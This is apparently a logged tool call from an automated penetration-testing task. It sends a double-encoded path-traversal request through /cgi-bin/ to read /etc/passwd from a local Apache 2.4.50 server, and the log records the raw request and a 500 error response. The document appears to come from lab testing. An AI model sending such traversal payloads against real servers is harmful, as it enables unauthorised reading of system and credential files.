# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: cgi_bin_double_encode_traversa
- **Call ID**: 3KZ4wnT9L6ELW5h2QKpAHT5IyIc

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    GET /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1
    Host: 127.0.0.1:32809
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Accept: */*
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32809/cgi-bin/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/etc/passwd (https=false)
[info] request packet (237 bytes):
GET /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: */*


[info] remote 127.0.0.1:32809 is open
[info] dns: 190ns, connect: 212.9µs, server: 4.951345ms, total: 5.682065ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 528)
[info] request packet [size:237] saved to /home/djx/yakit-projects/temp/http-request-306094072.txt
[info] response packet [size:718] saved to /home/djx/yakit-projects/temp/http-response-3039810412.txt
[info] response packet (718 bytes):
HTTP/1.1 500 Internal Server Error
Date: Tue, 08 Dec 2026 20:53:17 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 528

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 you@example.com to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
</body></html>

``````````

## STDERR

(empty)
